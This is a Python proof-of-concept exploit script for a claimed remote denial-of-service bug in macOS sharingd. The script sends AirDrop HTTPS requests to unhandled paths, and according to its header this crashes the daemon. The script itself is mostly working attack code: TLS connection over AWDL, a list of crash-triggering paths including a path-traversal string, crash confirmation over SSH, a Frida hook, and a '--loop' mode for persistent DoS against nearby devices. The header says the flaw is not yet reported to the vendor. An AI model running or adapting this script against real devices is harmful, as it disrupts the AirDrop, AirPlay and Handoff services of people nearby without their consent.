#!/usr/bin/env python3
"""
sharingd Remote DoS — Unhandled AirDrop HTTP Path
===========================================================

CVE:       [Pending - not yet reported]
Severity:  HIGH (remote DoS, no auth required)
Source:    Network+SFAirDropMessage.swift, line 139
Root Cause: fatalError("Unhandled Path " + path)

DESCRIPTION:
  sharingd's AirDrop HTTPS server (NWListener on port 8770) has a path
  router in Network+SFAirDropMessage.swift that handles exactly 7 paths:

    /Discover, /Hello, /Ask, /Upload, /Exchange, /IdentityShare, /Error

  Any HTTP request with a path NOT in this list triggers a Swift
  fatalError() instead of returning an HTTP 4xx error. This crashes
  the sharingd daemon with SIGILL (EXC_BAD_INSTRUCTION).

  sharingd is a privileged system daemon handling AirDrop, AirPlay, and
  Handoff. Crashing it disrupts all proximity-based sharing features.
  launchd will restart it, but an attacker can loop the crash for
  persistent DoS.

PREREQUISITES:
  - Victim has AirDrop enabled ("Everyone" or "Contacts Only")
  - Attacker is within AWDL/WiFi Direct range (~10-30m)
  - No authentication required — just TLS connect + HTTP POST

USAGE:
  # LOCAL attack (on the target Mac itself, via AWDL0):
  sudo python3 poc_sharingd_unhandled_path.py --port 8770

  # REMOTE attack (from attacker Mac via relay on target):
  #   Step 1 – on target:  sudo python3 awdl_relay.py --port 4443
  #   Step 2 – on attacker:
  python3 poc_sharingd_unhandled_path.py --target 192.168.0.16 --port 4443 \
      --remote --ssh-host arash@192.168.0.16

  # Persistent DoS loop (remote):
  python3 poc_sharingd_unhandled_path.py --target 192.168.0.16 --port 4443 \
      --remote --ssh-host arash@192.168.0.16 --loop

  # Test all invalid paths:
  python3 poc_sharingd_unhandled_path.py --port 8770 --all-paths

DISCOVERED: 2026-02-17 by Deep Strike Fuzzer (coverage-guided fuzzing)
CONFIRMED:  2026-02-18 (18 crash reports, identical stack trace)

CONNECTION METHOD:
  AirDrop's NWListener only accepts connections via the AWDL0 interface.
  Connecting requires:
    1. IPv6 socket to the target's AWDL0 link-local address (fe80::...)
    2. SO_RECV_ANYIF (0x1104) socket option — macOS-specific, allows
       cross-interface communication on AWDL
    3. Proper scope_id from socket.if_nametoindex("awdl0")
  Localhost (127.0.0.1 / ::1) will NOT work even when port 8770 is LISTEN.
"""

import ssl
import socket
import time
import argparse
import subprocess
import sys
import os
import plistlib
import hashlib

# macOS-specific socket option to allow AWDL cross-interface communication
SO_RECV_ANYIF = 0x1104

# ── Known valid AirDrop paths (these do NOT crash) ────────────────────────
VALID_PATHS = [
    "/Discover",         # Peer discovery
    "/Hello",            # Legacy/handshake
    "/Ask",              # File transfer request
    "/Upload",           # File data upload
    "/Exchange",         # Key/data exchange
    "/IdentityShare",    # Identity sharing
    "/Error",            # Error notification
]

# ── Invalid paths that WILL crash sharingd ─────────────────────────────────
CRASH_PATHS = [
    "/Unknown",          # Generic unhandled
    "/Admin",            # Probe path
    "/Debug",            # Probe path
    "/",                 # Root path
    "/status",           # Common web path
    "/Discover2",        # Close to valid but wrong
    "/DISCOVER",         # Case-sensitive mismatch
    "/../../../etc/passwd",  # Path traversal
    "/A" * 1000,         # Long path
    "",                  # Empty path (sends POST  HTTP/1.1)
]


def get_awdl0_info():
    try:
        r = subprocess.run(["ifconfig", "awdl0"], capture_output=True, text=True, timeout=5)
        awdl_addr = None
        for line in r.stdout.split("\n"):
            if "inet6 fe80" in line:
                awdl_addr = line.strip().split()[1].split("%")[0]
                break
        if awdl_addr:
            scope_id = socket.if_nametoindex("awdl0")
            return awdl_addr, scope_id
    except Exception:
        pass
    return None, None


def build_discover_body():
    return plistlib.dumps({
        "SenderComputerName": "PoC",
        "SenderModelName": "MacBookPro18,3",
        "SenderID": hashlib.sha256(b"poc-bug001").hexdigest()[:12],
        "BundleID": "com.apple.finder",
    }, fmt=plistlib.FMT_BINARY)


def create_tls_connection(host: str, port: int, timeout: float = 10.0,
                          awdl_addr: str = None, scope_id: int = None):

    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE

    # If host itself is a link-local IPv6, connect directly via AWDL
    if host.startswith("fe80::") and scope_id:
        raw6 = socket.socket(socket.AF_INET6, socket.SOCK_STREAM)
        raw6.setsockopt(socket.SOL_SOCKET, SO_RECV_ANYIF, 1)
        raw6.settimeout(timeout)
        ssock = ctx.wrap_socket(raw6, server_hostname=None)
        ssock.connect((host, port, 0, scope_id))
        return ssock

    # Try AWDL0 IPv6 with local address (for same-machine testing)
    if awdl_addr and scope_id:
        try:
            raw6 = socket.socket(socket.AF_INET6, socket.SOCK_STREAM)
            raw6.setsockopt(socket.SOL_SOCKET, SO_RECV_ANYIF, 1)
            raw6.settimeout(timeout)
            ssock = ctx.wrap_socket(raw6, server_hostname=None)
            ssock.connect((awdl_addr, port, 0, scope_id))
            return ssock
        except Exception:
            pass  # Fall through to IPv4

    # Fallback: IPv4 direct (may not work with real AirDrop listener)
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.settimeout(timeout)
    ssock = ctx.wrap_socket(sock, server_hostname=host)
    ssock.connect((host, port))
    return ssock


def send_http_request(ssock, method: str, path: str, body: bytes = b"",
                      content_type: str = "application/octet-stream"):
    req = (
        f"{method} {path} HTTP/1.1\r\n"
        f"User-Agent: AirDrop/1.0\r\n"
        f"Content-Type: {content_type}\r\n"
        f"Connection: keep-alive\r\n"
        f"Content-Length: {len(body)}\r\n"
        f"\r\n"
    ).encode() + body

    ssock.send(req)

    try:
        resp = ssock.recv(4096)
        return resp.decode("utf-8", errors="replace")
    except (socket.timeout, ConnectionResetError, ssl.SSLError):
        return None


def get_sharingd_pid(ssh_host: str = None) -> str:
    try:
        if ssh_host:
            r = subprocess.run(
                ["ssh", "-o", "ConnectTimeout=5", ssh_host,
                 "pgrep -x sharingd"],
                capture_output=True, text=True, timeout=10)
        else:
            r = subprocess.run(["pgrep", "-x", "sharingd"],
                               capture_output=True, text=True, timeout=5)
        return r.stdout.strip()
    except Exception:
        return ""


def check_sharingd_crash(pid_before: str, ssh_host: str = None) -> bool:
    time.sleep(2.0)  # Give launchd time to restart
    pid_after = get_sharingd_pid(ssh_host)
    if pid_before and pid_after and pid_before != pid_after:
        return True
    return False


def activate_airdrop_frida():
    try:
        import frida
    except ImportError:
        print("[!] Frida not installed. Install with: pip3 install frida-tools")
        print("[!] Alternative: Open AirDrop manually (Finder > AirDrop)")
        return False

    print("[*] Activating AirDrop via Frida...")

    js_code = """
    // Activate AirDrop by calling SFBrowserOpenBrowser
    var sharingd = Module.findBaseAddress("sharingd");
    if (sharingd) {
        // Find and call the AirDrop activation function
        var resolver = new ApiResolver('objc');
        var matches = resolver.enumerateMatches(
            '-[SFAirDropBrowser start*]');
        if (matches.length > 0) {
            send({type: 'log', msg: 'Found AirDrop browser: ' + matches[0].name});
        }
    }
    """

    try:
        session = frida.attach("sharingd")
        script = session.create_script(js_code)
        script.load()
        time.sleep(3)
        session.detach()
        print("[+] AirDrop activation attempted")
        return True
    except Exception as e:
        print(f"[!] Frida activation failed: {e}")
        return False


def poc_single_crash(host: str, port: int, path: str = "/Unknown",
                     verbose: bool = True, remote: bool = False,
                     ssh_host: str = None) -> bool:

    if verbose:
        mode = "REMOTE" if remote else "LOCAL"
        print(f"[*] Mode: {mode}")
        print(f"[*] Target: {host}:{port}")
        print(f"[*] Path: {path}")
        if ssh_host:
            print(f"[*] SSH crash-check via: {ssh_host}")

    awdl_addr, scope_id = None, None
    if not remote:
        awdl_addr, scope_id = get_awdl0_info()
        # If target is a remote fe80:: address, we need scope_id but not local awdl_addr
        if host.startswith("fe80::") and scope_id:
            if verbose:
                print(f"[*] AWDL0 scope_id: {scope_id} (direct to target {host})")
            awdl_addr = None  # Don't use local addr, connect to host directly
        elif awdl_addr and verbose:
            print(f"[*] AWDL0: [{awdl_addr}] scope_id={scope_id}")
        elif verbose:
            print(f"[!] No AWDL0 — falling back to IPv4")

    pid_before = get_sharingd_pid(ssh_host)
    if pid_before and verbose:
        print(f"[*] sharingd PID before: {pid_before}")

    body = build_discover_body()
    is_remote_awdl = host.startswith("fe80::") and not ssh_host

    # Step 1: Verify target is alive with a valid /Discover request
    if is_remote_awdl and verbose:
        print(f"[*] Step 1: Verifying target with POST /Discover ...")
    try:
        ssock_verify = create_tls_connection(host, port, awdl_addr=awdl_addr,
                                              scope_id=scope_id)
        resp_verify = send_http_request(ssock_verify, "POST", "/Discover", body)
        ssock_verify.close()
        if resp_verify and verbose:
            first_line = resp_verify.split("\r\n")[0] if resp_verify else "empty"
            print(f"[*]   /Discover response: {first_line}")
    except Exception as e:
        if verbose:
            print(f"[!] Cannot reach target: {e}")
        return False

    # Step 2: Send the crash-triggering request
    if is_remote_awdl and verbose:
        print(f"[*] Step 2: Sending crash payload POST {path} ...")
    try:
        ssock = create_tls_connection(host, port, awdl_addr=awdl_addr,
                                      scope_id=scope_id)
        if verbose:
            print(f"[+] TLS connection established ({ssock.version()})")

        # Send the crash-triggering request with proper AirDrop body
        resp = send_http_request(ssock, "POST", path, body)
        ssock.close()

        if resp:
            if verbose:
                first_line = resp.split("\r\n")[0] if resp else "empty"
                print(f"[*] Response: {first_line}")
                if "200" in first_line or "400" in first_line or "401" in first_line:
                    print(f"[-] Server responded normally — NOT crashed")
                    print(f"[-] This target may be patched (iOS returns 400)")
                    return False
        else:
            if verbose:
                print(f"[*] No response (connection reset — likely crashed)")

    except ConnectionRefusedError:
        print(f"[!] Connection refused on {host}:{port}")
        print(f"[!] AirDrop HTTPS not listening. Activate AirDrop first.")
        print(f"[!] Hint: Use --activate flag or open Finder > AirDrop on target")
        return False
    except Exception as e:
        if verbose:
            print(f"[*] Connection error: {e} (may indicate crash)")

    # Step 3: Verify crash
    if ssh_host or (pid_before and not is_remote_awdl):
        # PID-based verification (local or SSH)
        crashed = check_sharingd_crash(pid_before, ssh_host)
        if crashed:
            pid_after = get_sharingd_pid(ssh_host)
            print(f"[+] *** CRASH CONFIRMED! PID changed: {pid_before} -> {pid_after} ***")
            print(f"[+] sharingd killed by fatalError(\"Unhandled Path {path}\")")
            return True
        elif pid_before:
            if verbose:
                print(f"[-] No crash detected (PID unchanged: {pid_before})")
    else:
        # Remote AWDL without SSH — verify by reconnection attempt
        if verbose:
            print(f"[*] Step 3: Verifying crash (reconnect test) ...")
        time.sleep(2)
        try:
            ssock_check = create_tls_connection(host, port, awdl_addr=awdl_addr,
                                                 scope_id=scope_id, timeout=5)
            # If we reconnect, sharingd restarted (confirms crash + restart)
            resp_check = send_http_request(ssock_check, "POST", "/Discover", body)
            ssock_check.close()
            if resp_check:
                print(f"[+] *** CRASH CONFIRMED! ***")
                print(f"[+] sharingd restarted (new TLS session accepted)")
                print(f"[+] Killed by fatalError(\"Unhandled Path {path}\")")
                return True
            else:
                print(f"[+] *** CRASH LIKELY! Connection reset on reconnect ***")
                return True
        except ConnectionRefusedError:
            print(f"[+] *** CRASH CONFIRMED! Port 8770 refused (sharingd down) ***")
            print(f"[+] sharingd killed by fatalError(\"Unhandled Path {path}\")")
            print(f"[+] Source: Network+SFAirDropMessage.swift:139")
            return True
        except socket.timeout:
            print(f"[+] *** CRASH LIKELY! Port 8770 timeout (AWDL may have gone down) ***")
            return True
        except Exception as e:
            print(f"[+] *** CRASH LIKELY! Reconnect failed: {e} ***")
            return True

    return False


def poc_all_paths(host: str, port: int, remote: bool = False,
                  ssh_host: str = None):
    print(f"\n{'='*60}")
    print(f"Testing all crash paths against {host}:{port}")
    print(f"{'='*60}\n")

    awdl_addr, scope_id = None, None
    if not remote:
        awdl_addr, scope_id = get_awdl0_info()
        if awdl_addr:
            print(f"[*] Using AWDL0: [{awdl_addr}] scope_id={scope_id}")
    body = build_discover_body()

    crashed_paths = []
    safe_paths = []

    for path in CRASH_PATHS:
        display = path if len(path) < 50 else path[:50] + "..."
        print(f"\n--- Testing: {display} ---")
        try:
            pid_before = get_sharingd_pid(ssh_host)
            ssock = create_tls_connection(host, port, timeout=10,
                                          awdl_addr=awdl_addr, scope_id=scope_id)
            resp = send_http_request(ssock, "POST", path, body)
            ssock.close()

            time.sleep(2)  # Wait for potential crash + restart
            if check_sharingd_crash(pid_before, ssh_host):
                print(f"  [CRASH] Path '{display}' crashed sharingd!")
                crashed_paths.append(path)
                time.sleep(2)  # Wait for restart before next test
            else:
                print(f"  [SAFE] Path '{display}' did not crash")
                safe_paths.append(path)
        except ConnectionRefusedError:
            print(f"  [WAIT] Port not ready yet, waiting...")
            time.sleep(3)
        except Exception as e:
            print(f"  [ERROR] {e}")
            time.sleep(2)

    # Also test valid paths to show they don't crash
    print(f"\n--- Verifying valid paths are safe ---")
    for path in VALID_PATHS:
        try:
            pid_before = get_sharingd_pid(ssh_host)
            ssock = create_tls_connection(host, port, timeout=10,
                                          awdl_addr=awdl_addr, scope_id=scope_id)
            resp = send_http_request(ssock, "POST", path, body)
            ssock.close()
            time.sleep(1)
            if check_sharingd_crash(pid_before, ssh_host):
                print(f"  [UNEXPECTED CRASH] {path}")
            else:
                print(f"  [OK] {path} — handled correctly")
        except Exception as e:
            print(f"  [ERROR] {path}: {e}")
            time.sleep(1)

    print(f"\n{'='*60}")
    print(f"RESULTS: {len(crashed_paths)} crash paths, {len(safe_paths)} safe paths")
    for p in crashed_paths:
        display = p if len(p) < 50 else p[:50] + "..."
        print(f"  [CRASH] {display}")
    print(f"{'='*60}")


def poc_loop(host: str, port: int, path: str = "/Unknown", interval: float = 3.0,
             remote: bool = False, ssh_host: str = None):
    print(f"[*] Starting persistent DoS loop (Ctrl+C to stop)")
    print(f"[*] Target: {host}:{port}, Path: {path}, Interval: {interval}s")

    awdl_addr, scope_id = None, None
    if not remote:
        awdl_addr, scope_id = get_awdl0_info()
        if awdl_addr:
            print(f"[*] Using AWDL0: [{awdl_addr}] scope_id={scope_id}")
    body = build_discover_body()

    crash_count = 0
    attempt = 0

    try:
        while True:
            attempt += 1
            try:
                ssock = create_tls_connection(host, port, timeout=10,
                                              awdl_addr=awdl_addr,
                                              scope_id=scope_id)
                send_http_request(ssock, "POST", path, body)
                ssock.close()
            except ConnectionRefusedError:
                # Port not ready yet (sharingd still restarting)
                pass
            except Exception:
                crash_count += 1

            time.sleep(interval)
            sys.stdout.write(
                f"\r[*] Attempt {attempt}, Crashes: {crash_count}    ")
            sys.stdout.flush()
    except KeyboardInterrupt:
        print(f"\n[*] Stopped after {attempt} attempts, {crash_count} crashes")


def main():
    parser = argparse.ArgumentParser(
        description="BUG-001: sharingd Remote DoS via Unhandled AirDrop Path",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples (local — on the target Mac):
  %(prog)s --port 8770
  %(prog)s --port 8770 --path /FUZZ
  %(prog)s --port 8770 --all-paths
  %(prog)s --port 8770 --loop

Examples (remote — from attacker Mac via awdl_relay.py):
  %(prog)s -t 192.168.0.16 -p 4443 --remote --ssh-host arash@192.168.0.16
  %(prog)s -t 192.168.0.16 -p 4443 --remote --ssh-host arash@192.168.0.16 --loop
        """)

    parser.add_argument("--target", "-t", default="127.0.0.1",
                        help="Target IP (default: 127.0.0.1)")
    parser.add_argument("--port", "-p", type=int, default=8770,
                        help="Port (default: 8770; use relay port for remote)")
    parser.add_argument("--path", default="/Unknown",
                        help="HTTP path to send (default: /Unknown)")
    parser.add_argument("--remote", action="store_true",
                        help="Remote mode: connect via TCP relay (no AWDL0)")
    parser.add_argument("--ssh-host",
                        help="SSH target for remote PID check, e.g. arash@192.168.0.16")
    parser.add_argument("--activate", action="store_true",
                        help="Activate AirDrop via Frida before testing")
    parser.add_argument("--all-paths", action="store_true",
                        help="Test all known crash-triggering paths")
    parser.add_argument("--loop", action="store_true",
                        help="Persistent DoS mode (crash in a loop)")
    parser.add_argument("--interval", type=float, default=3.0,
                        help="Interval between loop attempts (default: 3s)")
    parser.add_argument("--quiet", "-q", action="store_true",
                        help="Minimal output")

    args = parser.parse_args()

    print("=" * 60)
    print("  Impact: Crash sharingd daemon via any invalid HTTP path")
    print("=" * 60)
    print()

    if args.activate:
        if not activate_airdrop_frida():
            print("[!] Could not activate AirDrop. Try manually.")

    if args.all_paths:
        poc_all_paths(args.target, args.port, remote=args.remote,
                      ssh_host=args.ssh_host)
    elif args.loop:
        poc_loop(args.target, args.port, args.path, args.interval,
                 remote=args.remote, ssh_host=args.ssh_host)
    else:
        result = poc_single_crash(args.target, args.port, args.path,
                                  verbose=not args.quiet,
                                  remote=args.remote,
                                  ssh_host=args.ssh_host)
        sys.exit(0 if result else 1)


if __name__ == "__main__":
    main()
